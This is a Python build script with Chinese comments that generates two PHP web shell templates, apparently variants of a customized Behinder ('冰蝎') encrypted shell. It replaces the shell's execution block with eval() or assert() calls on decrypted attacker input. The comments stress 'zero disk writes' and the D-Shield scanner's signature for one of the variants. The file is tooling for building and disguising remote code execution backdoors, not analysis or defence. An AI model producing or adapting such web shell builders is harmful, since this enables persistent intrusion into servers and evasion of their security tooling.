# -*- coding: utf-8 -*-
"""从 php_univ7.php 派生两种固定执行器模板：
   php_univ_eval.php   —— eval（语言构造，PHP 4~8 全版本，零落盘，D盾有特征）
   php_univ_assert.php —— assert（函数，PHP 5~7.4 字符串执行，零落盘）
   AES/response 部分与 v7 完全一致，只换执行段；外层判断改为"报文含代码段"。"""
import os

SRC = r"D:/冰蝎二开/work/univ-build/freekill/php_univ7.php"
DST_DIR = r"D:/冰蝎二开/work/univ-build/freekill"

# 注意：v7 里 if 行首无 tab，块内行首为 tab
OLD = (
    "if(function_exists($fn9t)){\n"
    "\tob_start();\n"
    "\t$lm7e=$fn9t('',$cd4r);\n"
    "\t$lm7e();\n"
    "\t$ob=ob_get_clean();\n"
)

VARIANTS = {
    "php_univ_eval.php": (
        "if(isset($pl3[1])&&$pl3[1]!==''){\n"
        "\tob_start();\n"
        "\teval($cd4r);\n"
        "\t$ob=ob_get_clean();\n"
    ),
    "php_univ_assert.php": (
        "if(isset($pl3[1])&&$pl3[1]!==''){\n"
        "\tob_start();\n"
        "\t@assert($cd4r);\n"
        "\t$ob=ob_get_clean();\n"
    ),
}

t = open(SRC, encoding="utf-8").read()
assert OLD in t, "v7 exec block not found"
for name, new in VARIANTS.items():
    dst = os.path.join(DST_DIR, name)
    out = t.replace(OLD, new, 1)
    open(dst, "w", encoding="utf-8", newline="\n").write(out)
    print("WROTE", dst, len(out.encode("utf-8")), "bytes")
